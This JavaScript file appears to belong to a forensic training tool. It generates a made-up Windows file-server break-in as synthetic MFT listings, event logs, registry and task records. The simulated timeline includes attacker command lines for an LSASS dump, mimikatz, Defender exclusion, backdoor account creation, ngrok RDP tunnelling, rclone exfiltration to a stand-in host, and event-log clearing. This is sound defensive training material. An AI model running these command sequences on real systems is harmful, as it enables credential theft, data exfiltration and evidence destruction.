      add(PUB, "plink.exe", 9e5, d(10, "22:25:00"));
      add(PUB, "svhost.exe", 74e4, d(10, "22:42:11"));
      add(PD + "\\Intel", "svchost.exe", 55e3, d(10, "22:45:00"));
      add("PerfLogs", "ntds.dit", 48e6, d(10, "23:30:00"));
      add("Program Files (x86)\\ScreenConnect Client (a1b2c3d4e5f6a7b8)", "ScreenConnect.ClientService.exe", 95e3, d(10, "23:40:00"));
      // Wednesday 11 March: making sure of a way back in.
      add(TASKS, "OneDrive Sync Helper", 3600, d(11, "20:08:19")); add(TASKS, "WindowsUpdateCheck", 3400, d(11, "20:09:31")); add(TASKS, "ChromeUpdateTaskUser", 3500, d(11, "20:10:02"));
      add(W + "\\Tasks", "sync.job", 600, d(11, "20:11:00"));
      add(PD + STARTUP, "updater.lnk", 1200, d(11, "20:12:05"));
      add(roam(S) + STARTUP, "winlogon.vbs", 800, d(11, "20:12:40"));
      add(SYS + "\\GroupPolicy\\Machine\\Scripts\\Startup", "start.ps1", 900, d(11, "20:14:44"));
      add(roam(J) + "\\Microsoft\\Word\\STARTUP", "normal_update.dotm", 48e3, d(11, "20:16:00"));
      add(local(J) + "\\Temp", "helper.dll", 21e4, "2019-05-05 12:00:00", d(11, "20:20:40"), "", "back", d(11, "20:20:39"));
      add(PD + "\\Oracle\\Java", "jusched.exe", 33e4, "2018-03-03 08:00:00", d(11, "20:22:00"), "", "back", d(11, "20:21:58"));
      add(roam(J), "update.exe", 41e4, d(11, "20:24:00"));
      add(SYS + "\\spool\\drivers\\color", "colr.dll", 12e4, d(11, "20:26:00"));
      // Thursday 12 March: reading the shares and packing them up.
      for (const name of ["HR", "Staff files", "Payroll", "Payslips", "Pensions", "Finance", "Bank", "Customers", "Accounts", "Legal", "IT", "Admin", "passwords 2231.xlsx", "Removable Disk (E)"])
        add(roam(J) + "\\Microsoft\\Windows\\Recent", name + ".lnk", 900, d(12, clock(21)));
      add(roam(J) + "\\Microsoft\\Windows\\Recent\\AutomaticDestinations", RECENT_LIST, 3e4, "2022-01-01 10:00:00", d(12, "23:22:30"));
      papers(J, this, 5, d(12, "23:22:30"));
      ran("7z.exe", d(12, "22:50:01"), d(12, "23:52:30")); ran("winrar.exe", d(12, "23:10:00"));
      add("PerfLogs", "hr_staff_files.7z", 24e8, d(12, "22:52:40"), d(12, "23:20:00"));
      add(PD, "customers.rar", 88e7, d(12, "23:12:00"), d(12, "23:30:00"));
      add(PUB, "finance_2026.7z", 11e8, d(12, "23:22:00"), d(12, "23:40:00"));
      add(W + "\\Temp", "payroll.zip", 61e7, d(12, "23:41:00"), d(12, "23:55:00"), "", "gone");
      // Friday 13 March: sending it out.
      add(home(J) + "\\Downloads", "MEGAsyncSetup64.exe", 87e6, d(13, "22:18:46"));
      add(local(J) + "\\MEGAsync", "MEGAsync.exe", 5e7, d(13, "22:20:00")); add(local(J) + "\\Mega Limited\\MEGAsync", "MEGAsync.cfg", 4e3, d(13, "22:21:00"), d(13, "23:59:00")); ran("megasync.exe", d(13, "22:21:10"), d(13, "23:58:00"));
      add(PUB, "rclone.exe", 58e6, d(13, "22:38:10"), d(13, "22:38:10"), "", "gone");
      add(home(J) + "\\.config\\rclone", "rclone.conf", 620, d(13, "22:39:02"), d(13, "22:39:50"));
      ran("rclone.exe", d(13, "22:41:07"), d(14, "01:58:22"));
      add(PUB, "WinSCP.exe", 26e6, d(13, "23:03:00")); add(roam(A), "WinSCP.ini", 8e3, d(13, "23:05:00"), d(13, "23:31:00")); ran("winscp.exe", d(13, "23:04:00"));
      // Saturday 14 March: covering tracks. Friday 20 March: back again.
      ran("wevtutil.exe", d(14, "02:01:50")); ran("vssadmin.exe", d(14, "02:03:10")); ran("sdelete64.exe", d(14, "02:04:00")); ran("fsutil.exe", d(14, "02:06:00"));
      add(PUB, "sdelete64.exe", 3e5, d(14, "02:03:40"), d(14, "02:03:40"), "", "gone");
      add(PUB, "clean.bat", 300, d(14, "02:04:30"), d(14, "02:04:30"), "", "gone");
      for (const ext of ["7z", "rar", "exe"]) add("$Recycle.Bin\\S-1-5-21-1111111111-2222222222-3333333333-1104", `$I${hex(6)}.${ext}`, 130, d(14, "02:05:1" + ext.length));
      add(TASKS, "GoogleUpdaterTaskSystem127", 3400, d(20, "09:20:00"));
      },
      left(x) {
        const pub = "C:\\Users\\Public\\", any = "C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe", support = "C:\\Program Files (x86)\\ScreenConnect Client (a1b2c3d4e5f6a7b8)\\";
        const conf = `C:\\${home(J)}\\.config\\rclone\\rclone.conf`, mega = `C:\\${local(J)}\\MEGAsync\\`, update = `C:\\${roam(J)}\\update.exe`, intel = "C:\\ProgramData\\Intel\\svchost.exe", java = "C:\\ProgramData\\Oracle\\Java\\jusched.exe", python = `C:\\${local(J)}\\WPy64-31180\\python\\pythonw.exe`;
        pasted(x, 2);
        x.user(J).hand.push("cmd.exe", "powershell.exe", "anydesk.exe", "adfind.exe", "sharphound.exe", "mimikatz.exe", "mstsc.exe", "ngrok.exe", "7z.exe", "winrar.exe", "megasync.exe", "rclone.exe");
        x.user(A).hand.push("winscp.exe");
        // Wednesday 4 March: AnyDesk. The first call is turned away, the second let in.
        x.visit(J, at(4, "19:00:50"), "https://anydesk.com/en/downloads/windows", "AnyDesk for Windows");
        x.got(J, at(4, "19:01:34"), "https://download.anydesk.com/AnyDesk.exe", 53e5);
        x.installed("AnyDesk", "ad 9.0", "AnyDesk Software GmbH", at(4, "19:02:12"), "C:\\Program Files (x86)\\AnyDesk\\");
        x.service("AnyDesk", `"${any}" --service`, at(4, "19:02:14"), J, 2, "AnyDesk Service");
        x.link("AnyDesk.lnk", { target: any, args: "--control" });
        const calls = [[4, "19:07"], [5, "20:02"], [9, "21:55"], [13, "21:31"], [20, "09:12"]], CALLER = "731900245";
        x.sessions([{ t: at(4, "19:05:00"), how: "REJECTED", id: CALLER }, ...calls.map(([day, time], i) => ({ t: at(day, time + ":00"), how: i ? "Password" : "User", id: CALLER }))]);
        x.traces("ad_svc.trace", [{ t: at(4, "19:03:01"), says: "main - Service started" }, ...calls.flatMap(([day, time]) => [{ t: at(day, time + ":00") - 12, from: "198.51.100.77:51820" }, { t: at(day, time + ":00") - 6, accepted: true }]), { t: at(20, "09:31:00"), says: "main - Session closed" }]);
        x.traces("ad.trace", [{ t: at(4, "19:02:30"), says: "main - Started" }, { t: at(5, "20:39:40"), received: true }, { t: at(13, "21:38:10"), sent: "C:\\Users\\Public" }, { t: at(13, "21:40:00"), says: "main - Window closed" }]);
        x.sent(any, J, at(13, "21:30:20"), at(13, "21:59:00"), 34e7, 12e6);
        // Thursday 5 and Friday 6 March: looking around.
        for (const [time, name, line] of [["20:10:02", "whoami.exe", "whoami"], ["20:10:40", "nltest.exe", "nltest /dclist:example"], ["20:11:15", "systeminfo.exe", "systeminfo"], ["20:12:00", "quser.exe", "quser"], ["20:20:00", "dsquery.exe", "dsquery server"]]) x.process(at(5, time), J, "C:\\Windows\\System32\\" + name, line, CMD);
        x.process(at(5, "20:31:10"), J, pub + "AdFind.exe", "AdFind.exe -h", CMD);
        x.process(at(6, "21:03:10"), J, pub + "SharpHound.exe", "SharpHound.exe --help", CMD);
        // Monday 9 March: passwords. Defender catches the first tool, so its folder is put out of Defender's sight.
        x.caught(at(9, "22:01:30"), J, "HackTool:Win32/Mimikatz", "C:\\ProgramData\\mimikatz.exe"); x.caught(at(9, "22:10:20"), J, "HackTool:Win32/LaZagne", "C:\\Windows\\Temp\\lazagne.exe"); x.caught(at(10, "22:42:30"), J, "Trojan:Win32/MadeUp", pub + "svhost.exe");
        x.shell(at(9, "22:01:48"), J, "Add-MpPreference -ExclusionPath C:\\ProgramData");
        x.skipped("C:\\ProgramData", at(9, "22:01:50"));
        x.process(at(9, "22:02:00"), J, "C:\\ProgramData\\mimikatz.exe", "mimikatz.exe", CMD);
        x.process(at(9, "22:04:30"), J, "C:\\ProgramData\\procdump64.exe", "procdump64.exe -ma 716 C:\\Windows\\Temp\\lsass.dmp", CMD);
        // Tuesday 10 March: other machines, and tunnels. ngrok ends on this machine, so who comes through it has this machine's own address.
        x.process(at(10, "21:33:00"), J, pub + "PsExec64.exe", "PsExec64.exe \\\\WS01 cmd", CMD);
        x.service("PSEXESVC", "%SystemRoot%\\PSEXESVC.exe", at(10, "21:33:03"), J, 3);
        x.wentTo(J, "WS01", at(10, "21:45:00"), "WS01\\svc_backup"); x.wentTo(J, "10.0.0.31", at(13, "21:48:00"), "");
        x.saved(J, "Default.rdp", { "full address": "WS01", username: "WS01\\svc_backup" });
        x.shared(J, "\\\\WS01\\C$", at(10, "21:46:30"));
        x.visit(J, at(10, "22:00:30"), "https://ngrok.com/download", "Download ngrok");
        x.got(J, at(10, "22:01:10"), "https://files.example.net/ngrok-v3-stable-windows-amd64.zip", 11e6);
        x.process(at(10, "22:03:30"), J, pub + "ngrok.exe", "ngrok.exe tcp 3389", CMD);
        x.signIn(at(10, "22:08:10"), B, 10, "127.0.0.1"); x.session(B, at(10, "22:08:12"), at(10, "22:51:00"), "127.0.0.1");
        x.sent(pub + "ngrok.exe", J, at(10, "22:03:30"), at(10, "23:50:00"), 12e7, 3e7);
        x.putty(J, "tunnel", { host: "tunnel.example.net", user: "ops", t: at(10, "22:26:00") });
        x.service("IntelGraphicsHelper", intel, at(10, "22:45:30"), J, 2, "Intel Graphics Helper");
        x.service("ScreenConnect Client (a1b2c3d4e5f6a7b8)", `"${support}ScreenConnect.ClientService.exe" "?e=Access&y=Guest&h=relay.example.net&p=8041"`, at(10, "23:40:20"), J, 2);
        x.installed("ScreenConnect Client (a1b2c3d4e5f6a7b8)", "25.2.4.9229", "ScreenConnect Software", at(10, "23:40:22"), support);
        x.history(A, ["Get-Service", "Get-EventLog -LogName System -Newest 20", "Get-SmbShare", "Get-SmbOpenFile", "ipconfig /all", "Test-NetConnection WS01 -Port 3389"]);
        // Wednesday 11 March: ways back in. The star has net ask for the password, so none is written down.
        x.process(at(11, "20:05:09"), J, "C:\\Windows\\System32\\net.exe", "net user support * /add", CMD);
        x.newAccount(X, J, at(11, "20:05:10"));
        // The new account is tried on the shares from the other machine the same night, and used from there the next day.
        x.reached(X, "10.0.0.31", at(11, "20:41:00"), 4); x.reached(X, "10.0.0.31", at(12, "21:10:00"), 58);
        x.task("OneDrive Sync Helper", { who: J, command: update, args: "/background", trigger: "logon" });
        x.task("WindowsUpdateCheck", { who: "SYSTEM", command: intel, args: "/check", trigger: "startup", hidden: true });
        x.task("ChromeUpdateTaskUser", { who: J, command: "powershell.exe", args: `-WindowStyle Hidden -File C:\\${roam(J)}\\script.ps1`, trigger: "daily" });
        x.link("updater.lnk", { target: java });
        x.starts(J, "Updater", `"${update}" /background`, at(11, "20:24:20"));
        x.starts("", "JavaUpdate", `"${java}"`, at(11, "20:22:20"));
        // Thursday 12 March: the shares, a USB drive that was here once before, and the archives.
        x.usb("Example", "Flash_Drive", "AA00112233445566", { first: seconds("2026-02-17 11:52:10"), last: at(12, "21:04:00"), out: at(12, "23:58:00") });
        x.away.push([["This PC", "E:\\", "Staff copies"], at(12, "22:14:00")], [["This PC", "E:\\", "Payroll copies"], at(12, "22:19:00")]);
        x.opened.push({ path: "E:\\Staff copies\\Contracts 2026.xlsx", t: at(12, "22:15:10") }, { path: "E:\\Payroll copies\\Pay run March 2026.xlsx", t: at(12, "22:20:40") });
        x.typedPaths(J, ["E:\\", "C:\\PerfLogs", "\\\\WS01\\C$"], at(12, "22:13:20"));
        x.process(at(12, "22:50:01"), J, "C:\\Program Files\\7-Zip\\7z.exe", "7z.exe a C:\\PerfLogs\\hr_staff_files.7z \"C:\\Example Ltd\\HR\"", CMD);
        x.packed(J, ["C:\\Windows\\Temp\\payroll.zip", "C:\\Users\\Public\\finance_2026.7z", "C:\\PerfLogs\\hr_staff_files.7z"], at(12, "23:41:00"));
        // Friday 13 March: sending it out.
        x.shell(at(13, "22:05:50"), J, "powershell.exe -EncodedCommand " + ENCODED);
        x.visit(J, at(13, "22:17:20"), "https://mega.nz/", "MEGA"); x.visit(J, at(13, "22:52:00"), "https://gofile.io/uploadFiles", "Gofile upload");
        x.got(J, at(13, "22:18:40"), "https://mega.nz/MEGAsyncSetup64.exe", 87e6);
        x.installed("MEGAsync", "5.2", "Mega Limited", at(13, "22:20:20"), mega, J);
        x.history(J, ["whoami", "nltest /dclist:example", "cd C:\\Users\\Public", "Add-MpPreference -ExclusionPath C:\\ProgramData", ".\\ngrok.exe tcp 3389", "powershell.exe -EncodedCommand " + ENCODED, "dir C:\\PerfLogs",
          "Invoke-WebRequest https://files.example.net/rclone.zip -OutFile C:\\Users\\Public\\rclone.zip"]);
        x.process(at(13, "22:41:07"), J, pub + "rclone.exe", `rclone.exe copy C:\\PerfLogs offsite:archive --config ${conf}`, CMD);
        x.process(at(13, "23:20:40"), J, pub + "rclone.exe", `rclone.exe copy "C:\\Example Ltd" offsite:shares --config ${conf}`, CMD);
        x.rclone(J, { offsite: { type: "sftp", host: "files.example.net", user: "archive", pass: "made-up" }, spare: { type: "mega", user: "drop@example.net", pass: "made-up" } });
        x.winscp(A, [{ name: "drop", host: "files.example.net", port: 22, user: "drop" }]);
        x.savedCopy(A, { host: "files.example.net", user: "drop", t: at(13, "23:05:30") });
        x.sent(mega + "MEGAsync.exe", J, at(13, "22:21:10"), at(13, "23:58:00"), 24.5e8, 41e6);
        x.sent(pub + "rclone.exe", J, at(13, "22:41:07"), at(14, "01:58:22"), 71e8, 52e6);
        x.sent(pub + "WinSCP.exe", A, at(13, "23:04:00"), at(13, "23:31:00"), 8.9e8, 9e6);
        // Saturday 14 March: the logs. Friday 20 March: back again.
        x.shell(at(14, "02:01:48"), J, "wevtutil cl Security; wevtutil cl System");
        x.cleared(J, at(14, "02:02:09"));
        x.process(at(20, "09:11:40"), J, any, `"${any}"`, DESKTOP);
        x.task("GoogleUpdaterTaskSystem127", { who: J, command: python, args: "-m http.client", trigger: { kind: "daily", every: 60 } });
        // A service with an old password fails over and over too: not every run of failures is somebody guessing.
        for (let i = 0; i < 26; i++) x.failed(at(9, "00:00:20") + i * 3600, B, "10.0.0.31");
      },
    },
  ];

  const HEADER = "EntryNumber,SequenceNumber,InUse,ParentEntryNumber,ParentSequenceNumber,ParentPath,FileName,Extension,FileSize,IsDirectory,IsAds,Created0x10,Created0x30,LastModified0x10,LastRecordChange0x10,LastAccess0x10";
  // An MFTECmd listing, so the demo has created and last opened times and deleted records. With no ``id`` it is the long one.
  // For a collection (``kept`` given) every folder has a line and a record number, as a real $MFT has, so the
  // change journal's records can be put in their folders, and ``kept`` is told each line that was written.
  function listing(id, kept) {
    const at = STORIES.findIndex((s) => s.id === id), chosen = STORIES[at < 0 ? STORIES.length - 1 : at];
    seed = 4242 + STORIES.indexOf(chosen);  // each one is the same every time
    story = [];
    chosen.tell();
    let n = 0, entry = 100;
    const stamp = (text, zero) => (text ? `${text}.${zero ? "0000000" : 1000000 + (n++ * 7919) % 8999999}` : "");
    const quote = (text) => `"${text.replace(/"/g, '""')}"`;
    const old = "2019-12-07 09:00:00.1234567", dirs = new Map([["", 5]]), dirLines = [[5, 5, "True", 5, 5, '""', '"."', "", 0, "True", "False", old, "", old, old, ""].join(",")];
    const dir = (path) => {
      if (dirs.has(path)) return dirs.get(path);
      const cut = path.lastIndexOf("\\"), up = dir(cut < 0 ? "" : path.slice(0, cut)), number = entry++;
      dirs.set(path, number);
      dirLines.push([number, 1, "True", up, up === 5 ? 5 : 1, quote(cut < 0 ? "." : ".\\" + path.slice(0, cut)), quote(path.slice(cut + 1)), "", 0, "True", "False", old, "", old, old, ""].join(","));
      return number;
    };
    const line = (row) => {
      const [folder, name, bytes, created, changed, opened, flag, born] = row, dot = name.lastIndexOf("."), up = kept ? dir(folder) : 5;
      // Some deleted records have been used again since: only the change journal still has their names.
      const lost = kept && flag === "gone" && !/\.(7z|rar|zip)$/.test(name) && kept.lost++ % 2 === 0;
      if (kept) kept.rows.push({ entry, up, folder, name, bytes, created, changed, flag, born, lost });
      const text = [entry++, 1, flag === "gone" ? "False" : "True", up, up === 5 ? 5 : 1, quote(folder ? ".\\" + folder : "."), quote(name), dot > 0 ? name.slice(dot) : "", Math.round(bytes), "False", "False",
        stamp(created, flag === "back"), stamp(born), stamp(changed), stamp(changed), stamp(opened)].join(",");
      return lost ? null : text;
    };
    // Most of the files in those folders were opened in the two hours they were taken.
    const lines = rows.map(([path, bytes, when], i) => {
      const cut = path.lastIndexOf("\\");
      return line([path.slice(3, cut), path.slice(cut + 1), bytes, when, when, openedAt([path, bytes, when], i, chosen.took)]);
    });
    const told = story.map(line).filter(Boolean);
    if (kept) Object.assign(kept, { dir, dirLines, chosen });
    const name = at < 0 ? "Made-up example.csv" : `Made-up break-in, ${chosen.title}.csv`;
    return { name, text: () => [HEADER, ...(kept ? dirLines : []), ...lines, ...told].join("\r\n") };
  }
  function file(id) {
    const { name, text } = listing(id, null);
    return new File([text()], name, { type: "text/csv" });
  }

  // ---- a made-up collection: the listing, with the change journal, Prefetch files, Recycle Bin records,
  // registry hives, event logs, SRUM, shortcuts, tasks and small text files a collector would bring back with it. They are written in the files' own formats, so the page reads them as it
  // would real ones.
  const bytes = (size) => {
    const b = new Uint8Array(size), v = new DataView(b.buffer);
    return { b, u16: (o, n) => v.setUint16(o, n, true), u32: (o, n) => v.setUint32(o, n >>> 0, true),
      u64: (o, n) => { v.setUint32(o, n % 4294967296, true); v.setUint32(o + 4, Math.floor(n / 4294967296), true); },
      text: (o, t) => { for (let i = 0; i < t.length; i++) v.setUint16(o + i * 2, t.charCodeAt(i), true); } };
  };
  const seconds = (stamp) => Date.parse(stamp.replace(" ", "T") + "Z") / 1000;
  const stampOf = (s) => new Date(s * 1000).toISOString().slice(0, 19).replace("T", " ");
  const fileTime = (stamp) => (seconds(stamp) + 11644473600) * 1e7; // a whole number of seconds, so it is exact
  const MADE = 0x100, GONE = 0x200, OLD = 0x1000, NEW = 0x2000, WROTE = 0x2, TIMES = 0x8000, CLOSE = 0x80000000;

  // Where programs that have no line in the listing live.
  const OFFICE = "Program Files\\Microsoft Office\\root\\Office16", CHROME = "Program Files\\Google\\Chrome\\Application";
  const PLACES = { "7z.exe": "Program Files\\7-Zip", "winrar.exe": "Program Files\\WinRAR", "chrome.exe": CHROME, "msedge.exe": "Program Files (x86)\\Microsoft\\Edge\\Application",
    "excel.exe": OFFICE, "winword.exe": OFFICE, "outlook.exe": OFFICE, "explorer.exe": W, "adfind.exe": PUB, "procdump64.exe": PD };
  // Where the folders with a shortcut of their own are, under Example Ltd.
  const SHARED = { HR: "HR", "Staff files": "HR\\Staff files", Payroll: "Payroll", Payslips: "Payroll\\Payslips", Pensions: "Payroll\\Pensions", Finance: "Finance", Bank: "Finance\\Bank", Customers: "Customers", Accounts: "Customers\\Accounts", Legal: "Legal", IT: "IT", Admin: "IT\\Admin" };
  const AUDIT = "Microsoft-Windows-Security-Auditing", SCM = "Service Control Manager", RDP_LOG = "Microsoft-Windows-TerminalServices-LocalSessionManager", GUARD = "Microsoft-Windows-Windows Defender",
    TIMER = "Microsoft-Windows-TaskScheduler", BITS = "Microsoft-Windows-Bits-Client", SHELL = "Microsoft-Windows-PowerShell", CLEARED = "http://manifests.microsoft.com/win/2004/08/windows/eventlog";
  const CV = "Microsoft\\Windows NT\\CurrentVersion", WCV = "Microsoft\\Windows\\CurrentVersion\\", CS = "ControlSet001\\", SVC = CS + "Services\\", EXPLORER = "Software\\" + WCV + "Explorer\\";
  const STICK = { drive: "removable", label: "BACKUP", serial: "1A2B-3C4D" };

  // Windows' own records of the same days: registry hives, event logs, SRUM, shortcuts, tasks, histories and the
  // tools' own logs. A story's ``left`` is given ``x`` and says what happened; what an ordinary machine has is
  // added here. Every file is one the listing has a line for, and times come from those lines where they can.
  // A kind whose maker is not there is left out.
  function records({ rows: all, chosen }) {
    const makers = window.TRAWL_MAKERS || {}, maker = (kind) => (makers[kind] ? makers[kind]() : null);
    const reg = maker("registry"), evtx = maker("evtx"), srum = maker("srum"), links = maker("links"), browser = maker("browser"), text = maker("text"), weblog = maker("weblog"), out = [];
    const put = (folder, name, content) => out.push({ file: new File([content], name), path: `C/${folder.replaceAll("\\", "/")}/${name}` });
    const byName = new Map(), built = seconds(BUILT);
    for (const r of all) { const low = r.name.toLowerCase(); if (!byName.has(low)) byName.set(low, []); byName.get(low).push(r); }
    const lineOf = (name, folder) => {
      const r = (byName.get(name.toLowerCase()) || []).find((o) => folder === undefined || o.folder === folder);
      if (!r) throw new Error(`This story's listing has no line for ${name}.`);
      return r;
    };
    const ends = seconds(lineOf("SOFTWARE", SYS + "\\config").changed);
    // Each program's first and last run, as its newest Prefetch file has them, and where the program is.
    const runs = new Map();
    for (const r of all) {
      if (r.folder !== PF) continue;
      const exe = r.name.slice(0, r.name.lastIndexOf("-")).toLowerCase(), was = runs.get(exe), last = seconds(r.changed);
      if (!was || last > was.last) runs.set(exe, { first: seconds(r.created), last });
    }
    const fileOf = (exe) => (byName.get(exe) || []).find((r) => r.folder !== PF);
    const placeOf = (exe) => { const own = fileOf(exe); return `C:\\${own ? own.folder : PLACES[exe] || SYS}\\${own ? own.name : exe}`; };
    const onDisk = (path) => path.replace(/^C:/, "\\Device\\HarddiskVolume3");

    // ---- event logs
    const logs = new Map();
    const event = (channel, e) => { if (!logs.has(channel)) logs.set(channel, []); logs.get(channel).push(e); };
    const hex64 = (value) => ({ type: "hex64", value }), hex32 = (value) => ({ type: "hex32", value }), sid = (value) => ({ type: "sid", value });
    const guid = () => `${hex()}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`.toLowerCase();
    // "portal" is the account the staff web site runs as.
    const sidOf = (who) => (who === "portal" ? "S-1-5-82-1111111111-2222222222-3333333333-1111111111-2222222222" : SIDS[who]);
    const domainOf = (who) => (who === "SYSTEM" ? "NT AUTHORITY" : who === "portal" ? "IIS APPPOOL" : account(who).split("\\")[0]);
    const by = (who) => ({ SubjectUserSid: sid(sidOf(who)), SubjectUserName: who, SubjectDomainName: domainOf(who), SubjectLogonId: hex64(who === "SYSTEM" ? 0x3e7 : 0x8dcdc) });
    const windows = { SubjectUserSid: sid(SIDS.SYSTEM), SubjectUserName: "FS01$", SubjectDomainName: "EXAMPLE", SubjectLogonId: hex64(0x3e7) };
    const audit = (id, t, data) => event("Security", { id, t, provider: AUDIT, level: 0, data });

    const system = {}, software = {}, sam = {}, users = new Map(), webs = new Map(), typedIn = new Map(), usage = [], startup = new Map(), devices = [], services = [], still = [];
    let wiped = 0;
    // What the collector would say is still set to run: what a story left first, and the ordinary ones after it.
    const REMOTE = /anydesk|screenconnect|atera/i, HIDDEN = /^(?:C:\\(?:ProgramData|Users|Windows\\Temp)\\)/i;
    const stays = (kind, name, runs, where, who, t, off) => {
      const path = runs.replace(/^"/, "").replace(/%SystemRoot%/i, "C:\\Windows"), remote = REMOTE.test(name + runs), odd = HIDDEN.test(path) || /hidden/i.test(runs) || name === "PSEXESVC";
      still.push([remote || odd ? "first" : "ordinary", kind, name, runs, where, who, stampOf(t), "", kind === "Service" ? "yes" : "",
        remote ? "A remote access program that starts by itself: someone can reach this machine whenever it is on." : name === "PSEXESVC" ? "PsExec's service, left behind. It is how someone ran commands on this machine from another." : odd ? "It runs from a folder where programs do not normally live." : "", off]);
    };
    // User Access Logging: the server's own count of which account used its file shares from which address, by the day.
    // No random numbers here, so adding to it leaves every other record of a story as it was.
    const reach = new Map();
    const reached = (user, address, t, n = 6 + t % 17) => {
      const key = user + "|" + address, day = stampOf(t).slice(0, 10);
      if (!reach.has(key)) reach.set(key, { user, address, role: "File Server", first: t, last: t, days: {} });
      const row = reach.get(key);
      row.first = Math.min(row.first, t); row.last = Math.max(row.last, t); row.days[day] = (row.days[day] || 0) + n;
    };
    const x = {
      actor: J,       // whose hands the programs of the break-in ran under
      shares: false,  // true when the folders were opened as \\FS01\HR and not as C:\Example Ltd\HR
      away: [],       // folders on another drive: [where, when]
      opened: [],     // files on another drive: { path, t }
      viewer: [],     // TeamViewer sessions
      // What an account did by hand: ``hand`` is the programs it started, ``keys`` the rest of its registry.
      user(who) { if (!users.has(who)) users.set(who, { hand: [], keys: {} }); return users.get(who); },
      // ---- signing in
      // A story says when an account used the shares from another address: reached(who, address, when, how many times).
      reached: (who, address, t, n) => reached(account(who), address, t, n),
      signIn: (t, who, type, address = "-", station = "-") => { if (type === 3 && /^\d/.test(address) && !address.startsWith("127.")) reached(account(who), address, t); audit(4624, t, { ...windows, TargetUserSid: sid(sidOf(who)), TargetUserName: who, TargetDomainName: domainOf(who), TargetLogonId: hex64(0x9a001), LogonType: type, LogonProcessName: type === 3 ? "Kerberos" : "User32 ",
        AuthenticationPackageName: "Negotiate", WorkstationName: station, IpAddress: address, IpPort: address === "-" ? "-" : String(between(49200, 64000)), ElevatedToken: who === A || who === X ? "%%1842" : "%%1843" }); },
      failed: (t, who, address) => audit(4625, t, { ...windows, TargetUserSid: sid("S-1-0-0"), TargetUserName: who, TargetDomainName: "FS01", Status: hex32(0xc000006d), FailureReason: "%%2313", SubStatus: hex32(who === X || who === B || who === "administrator" ? 0xc000006a : 0xc0000064), LogonType: 3,
        LogonProcessName: "NtLmSsp ", AuthenticationPackageName: "NTLM", WorkstationName: "-", IpAddress: address, IpPort: "0" }),
      session(who, from, to, address) {
        const SessionID = between(2, 9);
        for (const [id, t, Address] of [[21, from, address], [22, from + 1, address], [24, to, address], [23, to + 4, ""]]) event(RDP_LOG + "/Operational", { id, t, provider: RDP_LOG, user: "EventXML", xmlns: "Event_NS", data: { User: account(who), SessionID, ...(Address ? { Address } : {}) } });
      },
      // ---- programs
      process: (t, who, path, command, parent) => audit(4688, t, { ...by(who), NewProcessId: hex64(between(2000, 9000)), NewProcessName: path, TokenElevationType: "%%1936", ProcessId: hex64(between(2000, 9000)), CommandLine: command,
        TargetUserSid: sid("S-1-0-0"), TargetUserName: "-", TargetDomainName: "-", TargetLogonId: hex64(0), ParentProcessName: parent }),
      shell: (t, who, words) => event(SHELL + "/Operational", { id: 4104, t, provider: SHELL, level: 5, sid: sidOf(who), data: { MessageNumber: 1, MessageTotal: 1, ScriptBlockText: words, ScriptBlockId: guid(), Path: "" } }),
      fetched: (t, who, url, name = "upd") => event(BITS + "/Operational", { id: 59, t, provider: BITS, sid: sidOf(who), data: { transferId: { type: "guid", value: `{${guid()}}` }, name, url, peer: "" } }),
      caught: (t, who, threat, path) => event(GUARD + "/Operational", { id: 1116, t, provider: GUARD, level: 3, sid: SIDS.SYSTEM, data: { "Product Name": "Microsoft Defender Antivirus", "Threat Name": threat, "Severity Name": "High", "Category Name": threat.startsWith("Hack") ? "Tool" : "Trojan",
        Path: "file:_" + path, "Detection User": account(who), "Action Name": "Not Applicable" } }),
      skipped(path, t) {
        event(GUARD + "/Operational", { id: 5007, t, provider: GUARD, level: 4, sid: SIDS.SYSTEM, data: { "Product Name": "Microsoft Defender Antivirus", "Old Value": "", "New Value": `HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\${path} = 0x0` } });
        software["Microsoft\\Windows Defender\\Exclusions\\Paths"] = { t, values: { [path]: 0 } };
      },
      // ---- ways back in
      service(name, image, t, who, start, shown) {
        services.push([name, image, t, start, shown]);
        stays("Service", name, image, "HKLM\\SYSTEM\\CurrentControlSet\\Services\\" + name, "LocalSystem", t, `1) sc.exe config "${name}" start= disabled 2) sc.exe stop "${name}"`);
        event("System", { id: 7045, t, provider: SCM, sid: sidOf(who), level: 4, data: { ServiceName: name, ImagePath: image, ServiceType: "user mode service", StartType: start === 2 ? "auto start" : "demand start", AccountName: "LocalSystem" } });
      },
      task(name, { who, command, args, trigger, hidden }) {
        const date = seconds(lineOf(name, TASKS).created);
        stays("Scheduled task", name, command + (args ? " " + args : ""), "\\" + name, who === "SYSTEM" ? who : account(who), date, `schtasks.exe /change /tn "\\${name}" /disable`);
        const author = who === "SYSTEM" ? who : account(who), esc = (s) => s.replace(/&/g, "&amp;").replace(/"/g, "&quot;");
        if (links) put(TASKS, name, links.task({ name, date, author, command, args, runAs: author, hidden, trigger }));
        audit(4698, date, { ...by(who), TaskName: "\\" + name, TaskContent: `<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Actions><Exec><Command>${esc(command)}</Command>${args ? `<Arguments>${esc(args)}</Arguments>` : ""}</Exec></Actions></Task>` });
        event(TIMER + "/Operational", { id: 106, t: date, provider: TIMER, sid: sidOf(who), data: { TaskName: "\\" + name, UserContext: author } });
      },
      // The Run key, of one account or of the machine when ``who`` is empty.
      starts(who, name, command, t) {
        stays("Starts at sign-in", name, command, (who ? "HKCU" : "HKLM") + "\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", who ? account(who) : "Everyone", t, `reg.exe delete "${who ? "HKCU" : "HKLM"}\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "${name}"`);
        (who ? x.user(who).keys : software)[(who ? "Software\\" : "") + WCV + "Run"] = { t, values: { [name]: command } }; },
      link(name, given) { startup.set(name, given); },
      account(who, { made, set = "", last = "", failed = "", times = 0, off = false }) {
        if (!reg) return;
        const rid = { [A]: 500, Guest: 501, DefaultAccount: 503, [B]: 1001, [X]: 1002 }[who], when = (stamp) => (stamp ? seconds(stamp) : 0), key = "SAM\\Domains\\Account\\Users\\";
        sam[key + "Names\\" + who] = { t: seconds(made), values: { "": reg.samRid(rid) } };
        sam[key + rid.toString(16).toUpperCase().padStart(8, "0")] = { values: { F: reg.samUser({ rid, lastSignIn: when(last), passwordSet: when(set), lastFailed: when(failed), signIns: times, off }) } };
      },
      newAccount(who, maker, t) {
